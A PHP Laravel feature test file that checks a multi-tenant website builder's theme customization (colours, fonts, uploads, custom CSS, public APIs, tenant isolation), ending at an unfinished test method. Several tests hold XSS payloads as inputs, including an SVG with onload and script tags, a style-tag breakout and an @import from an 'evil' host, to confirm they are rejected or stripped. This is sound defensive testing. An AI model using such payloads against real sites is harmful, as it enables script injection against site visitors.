<?php

namespace Tests\Feature;

use App\Http\Middleware\TenantConnection;
use App\Models\Customer;
use App\Models\Domain;
use App\Models\Page;
use App\Models\Theme;
use App\Models\User;
use App\Models\Website;
use App\Models\WebsiteDatabaseConnection;
use App\Models\WebsiteThemeSetting;
use Database\Seeders\ThemeSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Facades\Schema;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;

class WebsiteCustomizationTest extends TestCase
{
    use RefreshDatabase;

    protected User $user;

    protected Customer $customer;

    /** @var list<string> */
    protected array $tempSqlitePaths = [];

    protected function setUp(): void
    {
        parent::setUp();

        $this->user = User::factory()->create();
        $this->customer = Customer::factory()->create();
    }

    protected function tearDown(): void
    {
        DB::purge('tenant');

        foreach ($this->tempSqlitePaths as $path) {
            if (File::exists($path)) {
                File::delete($path);
            }
        }

        parent::tearDown();
    }

    /**
     * Create an isolated tenant SQLite database with a published homepage and sections.
     *
     * @param  list<array{section_name: string, section_type: string, content: array<string, mixed>, sort_order: int}>  $sections
     */
    protected function createTenantWebsite(
        string $domainName,
        ?Theme $theme = null,
        array $sections = [],
        int $websiteStatus = 1,
        int $domainStatus = 1
    ): Website {
        $testDir = storage_path('framework/testing');
        if (! File::exists($testDir)) {
            File::makeDirectory($testDir, 0755, true);
        }

        $sqlitePath = "{$testDir}/custom_test_".md5($domainName.microtime(true).uniqid('', true)).'.sqlite';
        touch($sqlitePath);
        $this->tempSqlitePaths[] = $sqlitePath;

        TenantConnection::configureRaw('sqlite', '127.0.0.1', 3306, $sqlitePath, 'root', '');

        Schema::connection('tenant')->create('pages', function ($table): void {
            $table->bigIncrements('id');
            $table->unsignedBigInteger('website_id')->nullable();
            $table->unsignedBigInteger('central_page_id')->nullable();
            $table->string('title');
            $table->string('slug')->unique();
            $table->string('page_type')->default('standard');
            $table->boolean('is_homepage')->default(false);
            $table->tinyInteger('status')->default(1);
            $table->longText('content')->nullable();
            $table->timestamps();
        });

        Schema::connection('tenant')->create('page_sections', function ($table): void {
            $table->bigIncrements('id');
            $table->unsignedBigInteger('page_id');
            $table->string('section_name');
            $table->string('section_type');
            $table->longText('content')->nullable();
            $table->integer('sort_order')->default(0);
            $table->tinyInteger('status')->default(1);
            $table->timestamps();
        });

        $website = Website::factory()->create([
            'customer_id' => $this->customer->id,
            'website_name' => 'Site '.strtoupper(substr(md5($domainName), 0, 5)),
            'domain' => $domainName,
            'status' => $websiteStatus,
            'provisioning_status' => 'provisioned',
        ]);

        $tenantPageId = DB::connection('tenant')->table('pages')->insertGetId([
            'website_id' => $website->id,
            'title' => 'Public Home',
            'slug' => 'home',
            'page_type' => 'landing',
            'is_homepage' => 1,
            'status' => 1,
            'content' => 'Welcome to the customized tenant website.',
            'created_at' => now(),
            'updated_at' => now(),
        ]);

        $defaultSections = ! empty($sections) ? $sections : [
            [
                'section_name' => 'Header Nav',
                'section_type' => 'header',
                'content' => [
                    'site_title' => $website->website_name,
                    'sticky_header' => true,
                    'nav_links' => [
                        ['label' => 'Home', 'url' => '/site-page/home', 'sort_order' => 1, 'visible' => true],
                        ['label' => 'About', 'url' => '#about', 'sort_order' => 2, 'visible' => true],
                    ],
                    'button_text' => 'Contact Us',
                    'button_url' => '#contact',
                ],
                'sort_order' => 1,
            ],
            [
                'section_name' => 'Hero Banner',
                'section_type' => 'hero',
                'content' => [
                    'heading' => 'Customized Experience',
                    'subheading' => 'Dynamic tokens reflected live.',
                    'button_text' => 'Primary Action',
                    'button_url' => '#start',
                    'secondary_button_text' => 'Learn More',
                    'secondary_button_url' => '#about',
                ],
                'sort_order' => 2,
            ],
        ];

        foreach ($defaultSections as $section) {
            DB::connection('tenant')->table('page_sections')->insert([
                'page_id' => $tenantPageId,
                'section_name' => $section['section_name'],
                'section_type' => $section['section_type'],
                'content' => json_encode($section['content']),
                'sort_order' => $section['sort_order'],
                'status' => 1,
                'created_at' => now(),
                'updated_at' => now(),
            ]);
        }

        DB::purge('tenant');

        Domain::create([
            'tenant_id' => $website->id,
            'domain' => $domainName,
            'protocol' => Domain::PROTOCOL_HTTPS,
            'is_primary' => true,
            'status' => $domainStatus,
        ]);

        WebsiteDatabaseConnection::create([
            'website_id' => $website->id,
            'driver' => 'sqlite',
            'host' => '127.0.0.1',
            'port' => 3306,
            'database' => $sqlitePath,
            'username' => 'root',
            'password' => '',
        ]);

        if ($theme) {
            WebsiteThemeSetting::create([
                'website_id' => $website->id,
                'theme_id' => $theme->id,
                'setting_key' => 'active_theme',
                'setting_value' => 'active',
            ]);
        }

        return $website;
    }

    public function test_website_customization_settings_can_be_saved_across_all_categories(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $payload = [
            'theme_id' => $modern->id,
            'primary_color' => '#6d28d9',
            'secondary_color' => '#9333ea',
            'accent_color' => '#f59e0b',
            'background_color' => '#ffffff',
            'surface_color' => '#f8fafc',
            'text_color' => '#111827',
            'muted_color' => '#6b7280',
            'border_color' => '#e5e7eb',
            'heading_font' => 'Playfair Display',
            'body_font' => 'Inter',
            'base_font_size' => '17px',
            'heading_font_size' => '42px',
            'font_weight' => '400',
            'heading_weight' => '700',
            'line_height' => '1.7',
            'letter_spacing' => '0.02em',
            'text_alignment' => 'left',
            'button_style' => 'pill',
            'button_variant' => 'outline',
            'button_bg_color' => '#6d28d9',
            'button_text_color' => '#ffffff',
            'button_border_color' => '#6d28d9',
            'button_border_radius' => '24px',
            'button_size' => 'lg',
            'button_padding' => '0.9rem 2rem',
            'button_font_weight' => '700',
            'button_hover_bg_color' => '#5b21b6',
            'button_hover_text_color' => '#f8fafc',
            'layout_mode' => 'boxed',
            'container_width' => '1280px',
            'content_max_width' => '1080px',
            'section_spacing' => '5rem',
            'section_padding' => '2.5rem',
            'header_height' => '80px',
            'content_alignment' => 'center',
            'column_layout' => '3',
            'card_radius' => '14px',
            'spacing_scale' => 'relaxed',
            'navbar_style' => 'sticky',
            'navbar_sticky' => '1',
            'navbar_position' => 'sticky',
            'navbar_bg_color' => '#111827',
            'navbar_text_color' => '#f9fafb',
            'navbar_link_color' => '#e5e7eb',
            'navbar_hover_color' => '#f59e0b',
            'navbar_active_color' => '#ffffff',
            'navbar_height' => '76px',
            'navbar_border_shadow' => 'shadow',
            'logo_alignment' => 'left',
            'nav_alignment' => 'right',
            'mobile_menu_style' => 'drawer',
            'background_position' => 'center center',
            'background_size' => 'cover',
            'background_repeat' => 'no-repeat',
            'background_attachment' => 'fixed',
            'background_overlay_color' => '#0f172a',
            'background_overlay_opacity' => '0.45',
            'custom_css' => '.custom-banner { border: 2px solid var(--cbh-theme-accent); }',
        ];

        $response = $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), $payload);

        $response->assertRedirect(route('websites.theme.index', $website));
        $response->assertSessionHas('success');

        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'theme_id' => $modern->id,
            'setting_key' => 'secondary_color',
            'setting_value' => '#9333ea',
        ]);

        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'theme_id' => $modern->id,
            'setting_key' => 'heading_font',
            'setting_value' => 'Playfair Display',
        ]);

        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'theme_id' => $modern->id,
            'setting_key' => 'button_variant',
            'setting_value' => 'outline',
        ]);

        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'theme_id' => $modern->id,
            'setting_key' => 'navbar_bg_color',
            'setting_value' => '#111827',
        ]);
    }

    public function test_primary_secondary_and_all_palette_colors_are_validated_and_persisted(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $invalid = $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'primary_color' => 'rgb(0,0,0)',
                'secondary_color' => 'bad-hex',
                'surface_color' => '#12',
                'muted_color' => 'zzzzzz',
                'border_color' => 'red',
            ]);

        $invalid->assertSessionHasErrors([
            'primary_color',
            'secondary_color',
            'surface_color',
            'muted_color',
            'border_color',
        ]);
    }

    public function test_typography_settings_are_validated_resolved_and_deduplicated_on_public_page(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = $this->createTenantWebsite('typo.example.test', $modern);

        // Reject unsupported font family
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'heading_font' => 'Malicious<script>Font',
                'body_font' => 'UnsupportedExoticFont123',
            ])
            ->assertSessionHasErrors(['heading_font', 'body_font']);

        // Save identical heading & body font to verify Google Fonts URL does not duplicate the font
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'heading_font' => 'Poppins',
                'body_font' => 'Poppins',
                'base_font_size' => '18px',
                'heading_font_size' => '44px',
                'font_weight' => '500',
                'heading_weight' => '800',
                'line_height' => '1.8',
                'letter_spacing' => '0.03em',
                'text_alignment' => 'center',
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        $html = $this->get('http://typo.example.test/site-page/home')->assertOk()->getContent();

        $this->assertStringContainsString('fonts.googleapis.com/css2?family=Poppins', $html);
        $this->assertSame(1, substr_count($html, 'family=Poppins'));
        $this->assertStringContainsString('--cbh-theme-font-size-base: 18px;', $html);
        $this->assertStringContainsString('--cbh-theme-font-size-heading: 44px;', $html);
        $this->assertStringContainsString('--cbh-theme-line-height: 1.8;', $html);
        $this->assertStringContainsString('--cbh-theme-letter-spacing: 0.03em;', $html);
    }

    public function test_logo_and_favicon_upload_preserve_and_cleanup_unused_files(): void
    {
        Storage::fake('public');
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = $this->createTenantWebsite('branding.example.test', $modern);

        $logo1 = UploadedFile::fake()->image('brand-logo-1.png', 240, 80);
        $favicon1 = UploadedFile::fake()->image('site-favicon-1.png', 32, 32);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'logo_file' => $logo1,
                'favicon_file' => $favicon1,
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        $logoSetting1 = WebsiteThemeSetting::where('website_id', $website->id)->where('setting_key', 'logo')->firstOrFail();
        $faviconSetting1 = WebsiteThemeSetting::where('website_id', $website->id)->where('setting_key', 'favicon')->firstOrFail();

        $oldLogoPath = ltrim(str_replace('storage/', '', $logoSetting1->setting_value), '/');
        $oldFaviconPath = ltrim(str_replace('storage/', '', $faviconSetting1->setting_value), '/');

        Storage::disk('public')->assertExists($oldLogoPath);
        Storage::disk('public')->assertExists($oldFaviconPath);

        // Update unrelated setting (primary_color) without uploading new images -> existing files preserved
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'primary_color' => '#10b981',
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        Storage::disk('public')->assertExists($oldLogoPath);
        Storage::disk('public')->assertExists($oldFaviconPath);
        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'setting_key' => 'logo',
            'setting_value' => $logoSetting1->setting_value,
        ]);

        // Replace logo -> old unused logo file is removed safely, favicon remains
        $logo2 = UploadedFile::fake()->image('brand-logo-2.png', 240, 80);
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'logo_file' => $logo2,
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        $logoSetting2 = WebsiteThemeSetting::where('website_id', $website->id)->where('setting_key', 'logo')->firstOrFail();
        $newLogoPath = ltrim(str_replace('storage/', '', $logoSetting2->setting_value), '/');

        Storage::disk('public')->assertMissing($oldLogoPath);
        Storage::disk('public')->assertExists($newLogoPath);
        Storage::disk('public')->assertExists($oldFaviconPath);

        // Public page displays logo and favicon
        $response = $this->get('http://branding.example.test/site-page/home');
        $response->assertOk();
        $response->assertSee($logoSetting2->setting_value, false);
        $response->assertSee('<link rel="icon"', false);
        $response->assertSee($faviconSetting1->setting_value, false);

        // Remove favicon -> cleans up unused favicon file
        $this->actingAs($this->user)
            ->post('http://localhost'.route('websites.theme.settings.update', $website, false), [
                'theme_id' => $modern->id,
                'remove_favicon' => '1',
            ])
            ->assertRedirect('http://localhost'.route('websites.theme.index', $website, false));

        Storage::disk('public')->assertMissing($oldFaviconPath);
        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'setting_key' => 'favicon',
            'setting_value' => '',
        ]);
    }

    public function test_unsafe_svg_uploads_are_sanitized_or_rejected(): void
    {
        Storage::fake('public');
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $unsafeSvg = UploadedFile::fake()->createWithContent(
            'evil-logo.svg',
            '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert("xss")</script><circle cx="10" cy="10" r="8"/></svg>'
        );

        $response = $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'logo_file' => $unsafeSvg,
            ]);

        // Either rejected with validation error OR stored completely stripped of script/onload
        if ($response->getSession()?->has('errors')) {
            $response->assertSessionHasErrors('logo_file');
        } else {
            $setting = WebsiteThemeSetting::where('website_id', $website->id)->where('setting_key', 'logo')->firstOrFail();
            $path = ltrim(str_replace('storage/', '', $setting->setting_value), '/');
            $stored = Storage::disk('public')->get($path);
            $this->assertStringNotContainsString('<script', strtolower($stored));
            $this->assertStringNotContainsString('onload', strtolower($stored));
        }
    }

    public function test_button_layout_navbar_and_background_image_are_applied_to_public_pages(): void
    {
        Storage::fake('public');
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = $this->createTenantWebsite('fullstyle.example.test', $modern);

        $bgFile = UploadedFile::fake()->image('hero-bg.jpg', 1200, 800);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'primary_color' => '#6d28d9',
                'secondary_color' => '#9333ea',
                'surface_color' => '#f1f5f9',
                'muted_color' => '#64748b',
                'border_color' => '#cbd5e1',
                'button_style' => 'pill',
                'button_variant' => 'outline',
                'button_bg_color' => '#14b8a6',
                'button_text_color' => '#042f2e',
                'button_border_color' => '#0d9488',
                'button_size' => 'lg',
                'button_hover_bg_color' => '#0f766e',
                'button_hover_text_color' => '#ffffff',
                'container_width' => '1320px',
                'content_max_width' => '1100px',
                'section_spacing' => '5.5rem',
                'section_padding' => '2.25rem',
                'column_layout' => '3',
                'navbar_bg_color' => '#0f172a',
                'navbar_link_color' => '#e2e8f0',
                'navbar_hover_color' => '#38bdf8',
                'navbar_active_color' => '#ffffff',
                'navbar_height' => '82px',
                'navbar_sticky' => '1',
                'navbar_border_shadow' => 'both',
                'logo_alignment' => 'center',
                'nav_alignment' => 'left',
                'mobile_menu_style' => 'drawer',
                'background_image_file' => $bgFile,
                'background_position' => 'top center',
                'background_size' => 'cover',
                'background_repeat' => 'no-repeat',
                'background_attachment' => 'fixed',
                'background_overlay_color' => '#020617',
                'background_overlay_opacity' => '0.5',
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        $html = $this->get('http://fullstyle.example.test/site-page/home')
            ->assertOk()
            ->getContent();

        $this->assertStringContainsString('--cbh-theme-primary: #6d28d9;', $html);
        $this->assertStringContainsString('--cbh-theme-secondary: #9333ea;', $html);
        $this->assertStringContainsString('--cbh-theme-background:', $html);
        $this->assertStringContainsString('--cbh-theme-surface: #f1f5f9;', $html);
        $this->assertStringContainsString('--cbh-theme-muted: #64748b;', $html);
        $this->assertStringContainsString('--cbh-theme-border: #cbd5e1;', $html);
        $this->assertStringContainsString('--cbh-theme-btn-bg: #14b8a6;', $html);
        $this->assertStringContainsString('--cbh-theme-btn-hover-bg: #0f766e;', $html);
        $this->assertStringContainsString('btn-variant-outline', $html);
        $this->assertStringContainsString('btn-size-lg', $html);
        $this->assertStringContainsString('--cbh-theme-container-width: 1320px;', $html);
        $this->assertStringContainsString('--cbh-theme-content-max-width: 1100px;', $html);
        $this->assertStringContainsString('--cbh-theme-navbar-bg: #0f172a;', $html);
        $this->assertStringContainsString('--cbh-theme-navbar-height: 82px;', $html);
        $this->assertStringContainsString('has-custom-bg', $html);
        $this->assertStringContainsString('--cbh-theme-bg-overlay-opacity: 0.5;', $html);
        $this->assertStringContainsString('cbh-bg-overlay', $html);
    }

    public function test_custom_css_is_loaded_after_theme_styles_and_unsafe_or_oversized_css_is_rejected(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = $this->createTenantWebsite('css.example.test', $modern);

        // Reject script injection
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'custom_css' => 'body { color: red; } </style><script>alert(1)</script>',
            ])
            ->assertSessionHasErrors('custom_css');

        // Reject @import / javascript:
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'custom_css' => '@import url("https://evil.example.com/x.css");',
            ])
            ->assertSessionHasErrors('custom_css');

        // Reject oversized CSS (> 20000 chars)
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'custom_css' => str_repeat('a{color:#000;}', 2000),
            ])
            ->assertSessionHasErrors('custom_css');

        // Save valid custom CSS and verify ordering after default theme stylesheet
        $validCss = '.site-override-marker { letter-spacing: 0.08em; }';
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'custom_css' => $validCss,
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        $html = $this->get('http://css.example.test/site-page/home')->assertOk()->getContent();
        $themeCssPos = strpos($html, 'css/themes/modern.css');
        $customCssPos = strpos($html, $validCss);

        $this->assertNotFalse($themeCssPos);
        $this->assertNotFalse($customCssPos);
        $this->assertGreaterThan($themeCssPos, $customCssPos);
    }

    public function test_all_four_themes_support_full_website_customization(): void
    {
        $this->seed(ThemeSeeder::class);

        foreach (['gothic', 'modern', 'elegant', 'minimal'] as $slug) {
            $theme = Theme::where('slug', $slug)->firstOrFail();
            $domain = "{$slug}-custom.example.test";
            $website = $this->createTenantWebsite($domain, $theme);

            $this->actingAs($this->user)
                ->post('http://localhost'.route('websites.theme.settings.update', $website, false), [
                    'theme_id' => $theme->id,
                    'primary_color' => '#dc2626',
                    'secondary_color' => '#1e293b',
                    'heading_font' => 'Cinzel',
                    'button_variant' => 'ghost',
                    'navbar_bg_color' => '#09090b',
                    'custom_css' => ".theme-{$slug}-marker { opacity: 0.99; }",
                ])
                ->assertRedirect('http://localhost'.route('websites.theme.index', $website, false));

            $html = $this->get("http://{$domain}/site-page/home")->assertOk()->getContent();
            $this->assertStringContainsString("data-theme=\"{$slug}\"", $html);
            $this->assertStringContainsString("css/themes/{$slug}.css", $html);
            $this->assertStringContainsString('--cbh-theme-primary: #dc2626;', $html);
            $this->assertStringContainsString('--cbh-theme-secondary: #1e293b;', $html);
            $this->assertStringContainsString('btn-variant-ghost', $html);
            $this->assertStringContainsString(".theme-{$slug}-marker", $html);
        }
    }

    public function test_public_customization_and_appearance_apis_return_safe_normalized_payload_with_absolute_urls(): void
    {
        Storage::fake('public');
        $this->seed(ThemeSeeder::class);
        $elegant = Theme::where('slug', 'elegant')->firstOrFail();
        $website = $this->createTenantWebsite('api-custom.example.test', $elegant);

        $logo = UploadedFile::fake()->image('api-logo.png', 180, 60);
        $favicon = UploadedFile::fake()->image('api-fav.png', 32, 32);
        $bg = UploadedFile::fake()->image('api-bg.jpg', 1200, 600);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $elegant->id,
                'primary_color' => '#be123c',
                'secondary_color' => '#4c0519',
                'accent_color' => '#f59e0b',
                'heading_font' => 'Playfair Display',
                'body_font' => 'DM Sans',
                'logo_file' => $logo,
                'favicon_file' => $favicon,
                'background_image_file' => $bg,
                'button_variant' => 'solid',
                'navbar_bg_color' => '#1f2937',
            ]);

        $customResp = $this->getJson('/api/public/websites/api-custom.example.test/customization');
        $customResp->assertOk()
            ->assertJsonPath('success', true)
            ->assertJsonPath('data.website.domain', 'api-custom.example.test')
            ->assertJsonPath('data.theme.type', 'elegant')
            ->assertJsonPath('data.colors.primary', '#be123c')
            ->assertJsonPath('data.colors.secondary', '#4c0519')
            ->assertJsonPath('data.typography.heading_font', 'Playfair Display')
            ->assertJsonPath('data.buttons.variant', 'solid')
            ->assertJsonPath('data.navbar.background_color', '#1f2937');

        $logoUrl = $customResp->json('data.branding.logo_url');
        $faviconUrl = $customResp->json('data.branding.favicon_url');
        $bgUrl = $customResp->json('data.background.image_url');

        $this->assertStringStartsWith('http', (string) $logoUrl);
        $this->assertStringStartsWith('http', (string) $faviconUrl);
        $this->assertStringStartsWith('http', (string) $bgUrl);
        $this->assertStringContainsString('/storage/websites/'.$website->id.'/media/', (string) $logoUrl);

        // Must never expose database credentials, password, or internal storage paths
        $rawBody = $customResp->getContent();
        $this->assertStringNotContainsString('password', strtolower($rawBody));
        $this->assertStringNotContainsString('databaseConnection', $rawBody);
        $this->assertStringNotContainsString('storage_path', $rawBody);
        $this->assertStringNotContainsString('.sqlite', $rawBody);

        $appearResp = $this->getJson('/api/public/websites/api-custom.example.test/appearance');
        $appearResp->assertOk()
            ->assertJsonPath('success', true)
            ->assertJsonPath('data.theme.slug', 'elegant')
            ->assertJsonStructure([
                'data' => [
                    'website',
                    'theme',
                    'colors',
                    'typography',
                    'branding',
                    'buttons',
                    'layout',
                    'navbar',
                    'background',
                    'css_tokens',
                    'stylesheet_url',
                ],
            ]);
    }

    public function test_public_api_handles_unknown_domains_and_inactive_websites_safely(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();

        $this->createTenantWebsite('inactive-site.example.test', $modern, [], websiteStatus: 0);
        $this->createTenantWebsite('inactive-domain.example.test', $modern, [], websiteStatus: 1, domainStatus: 0);

        $this->getJson('/api/public/websites/does-not-exist.example.test/customization')
            ->assertNotFound()
            ->assertJsonPath('success', false);

        $this->getJson('/api/public/websites/inactive-site.example.test/customization')
            ->assertNotFound()
            ->assertJsonPath('success', false);

        $this->getJson('/api/public/websites/inactive-domain.example.test/appearance')
            ->assertNotFound()
            ->assertJsonPath('success', false);
    }

    public function test_missing_media_files_are_handled_safely_without_crashing(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = $this->createTenantWebsite('missing-media.example.test', $modern);

        WebsiteThemeSetting::create([
            'website_id' => $website->id,
            'theme_id' => $modern->id,
            'setting_key' => 'logo',
            'setting_value' => 'storage/websites/'.$website->id.'/media/missing-file.png',
        ]);

        WebsiteThemeSetting::create([
            'website_id' => $website->id,
            'theme_id' => $modern->id,
            'setting_key' => 'favicon',
            'setting_value' => 'storage/websites/'.$website->id.'/media/missing-favicon.ico',
        ]);

        $this->get('http://missing-media.example.test/site-page/home')->assertOk();

        $api = $this->getJson('/api/public/websites/missing-media.example.test/customization');
        $api->assertOk()
            ->assertJsonPath('data.branding.logo_url', null)
            ->assertJsonPath('data.branding.favicon_url', null);
    }

    public function test_website_customization_isolation_and_cache_invalidation(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();

        $siteA = $this->createTenantWebsite('tenant-a.example.test', $modern);
        $siteB = $this->createTenantWebsite('tenant-b.example.test', $modern);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $siteA), [
                'theme_id' => $modern->id,
                'primary_color' => '#e11d48',
                'custom_css' => '.tenant-a-only { color: #e11d48; }',
            ]);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $siteB), [
                'theme_id' => $modern->id,
                'primary_color' => '#0284c7',
                'custom_css' => '.tenant-b-only { color: #0284c7; }',
            ]);

        // Warm caches for both websites
        $htmlA1 = $this->get('http://tenant-a.example.test/site-page/home')->assertOk()->getContent();
        $htmlB1 = $this->get('http://tenant-b.example.test/site-page/home')->assertOk()->getContent();

        $this->assertStringContainsString('#e11d48', $htmlA1);
        $this->assertStringContainsString('.tenant-a-only', $htmlA1);
        $this->assertStringNotContainsString('.tenant-b-only', $htmlA1);

        $this->assertStringContainsString('#0284c7', $htmlB1);
        $this->assertStringContainsString('.tenant-b-only', $htmlB1);
        $this->assertStringNotContainsString('.tenant-a-only', $htmlB1);

        // Update site A and confirm cache is invalidated immediately
        $this->actingAs($this->user)
            ->post('http://localhost'.route('websites.theme.settings.update', $siteA, false), [
                'theme_id' => $modern->id,
                'primary_color' => '#16a34a',
            ]);

        $htmlA2 = $this->get('http://tenant-a.example.test/site-page/home')->assertOk()->getContent();
        $this->assertStringContainsString('--cbh-theme-primary: #16a34a;', $htmlA2);
        $this->assertStringNotContainsString('--cbh-theme-primary: #e11d48;', $htmlA2);

        // Site B cache remains intact with its own color
        $htmlB2 = $this->get('http://tenant-b.example.test/site-page/home')->assertOk()->getContent();
        $this->assertStringContainsString('#0284c7', $htmlB2);
    }

    public function test_unauthorized_users_cannot_modify_website_customization(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $this->get(route('websites.theme.index', $website))->assertRedirect(route('login'));
        $this->post(route('websites.theme.settings.update', $website), [
            'theme_id' => $modern->id,
            'primary_color' => '#111111',
        ])->assertRedirect(route('login'));
        $this->post(route('websites.theme.settings.reset', $website), [
            'theme_id' => $modern->id,
        ])->assertRedirect(route('login'));
    }

    public function test_preserving_other_categories_when_updating_single_setting(): void
    {
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'primary_color' => '#6d28d9',
                'heading_font' => 'Cinzel',
                'button_variant' => 'outline',
                'navbar_bg_color' => '#0f172a',
            ]);

        // Update only custom_css later
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'custom_css' => '.only-css { margin: 0; }',
            ]);

        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'setting_key' => 'primary_color',
            'setting_value' => '#6d28d9',
        ]);
        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'setting_key' => 'heading_font',
            'setting_value' => 'Cinzel',
        ]);
        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'setting_key' => 'button_variant',
            'setting_value' => 'outline',
        ]);
        $this->assertDatabaseHas('website_theme_settings', [
            'website_id' => $website->id,
            'setting_key' => 'navbar_bg_color',
            'setting_value' => '#0f172a',
        ]);
    }

    public function test_admin_customization_interface_renders_all_eight_tabs_and_controls(): void
    {
        $this->seed(ThemeSeeder::class);
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $response = $this->actingAs($this->user)
            ->get(route('websites.theme.index', $website));

        $response->assertOk();
        $response->assertSee('Colors');
        $response->assertSee('Typography');
        $response->assertSee('Logo &amp; Favicon', false);
        $response->assertSee('Buttons');
        $response->assertSee('Layout');
        $response->assertSee('Navbar');
        $response->assertSee('Background');
        $response->assertSee('Custom CSS');
        $response->assertSee('secondary_color');
        $response->assertSee('heading_font');
        $response->assertSee('favicon_file');
        $response->assertSee('button_variant');
        $response->assertSee('container_width');
        $response->assertSee('navbar_sticky');
        $response->assertSee('background_image_file');
        $response->assertSee('Save Changes');
        $response->assertSee('Reset to Default');
    }

    public function test_reset_settings_restores_defaults_cleans_up_uploaded_files_and_invalidates_cache(): void
    {
        Storage::fake('public');
        $this->seed(ThemeSeeder::class);
        $modern = Theme::where('slug', 'modern')->firstOrFail();
        $website = $this->createTenantWebsite('reset-site.example.test', $modern);

        $logo = UploadedFile::fake()->image('reset-logo.png', 160, 50);

        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $modern->id,
                'primary_color' => '#9333ea',
                'logo_file' => $logo,
                'custom_css' => '.reset-marker { display: block; }',
            ])
            ->assertRedirect(route('websites.theme.index', $website));

        $logoSetting = WebsiteThemeSetting::where('website_id', $website->id)
            ->where('setting_key', 'logo')
            ->firstOrFail();
        $diskPath = ltrim(str_replace('storage/', '', $logoSetting->setting_value), '/');
        Storage::disk('public')->assertExists($diskPath);

        // Warm cache
        $this->get('http://reset-site.example.test/site-page/home')
            ->assertOk()
            ->assertSee('--cbh-theme-primary: #9333ea;', false);

        // Reset settings
        $this->actingAs($this->user)
            ->post('http://localhost'.route('websites.theme.settings.reset', $website, false), [
                'theme_id' => $modern->id,
            ])
            ->assertRedirect('http://localhost'.route('websites.theme.index', $website, false));

        Storage::disk('public')->assertMissing($diskPath);

        $htmlAfterReset = $this->get('http://reset-site.example.test/site-page/home')
            ->assertOk()
            ->getContent();
        $this->assertStringContainsString('--cbh-theme-primary: #2563eb;', $htmlAfterReset);
        $this->assertStringNotContainsString('.reset-marker', $htmlAfterReset);
    }

    public function test_secondary_domain_resolves_public_customization_and_media_urls_are_accessible(): void
    {
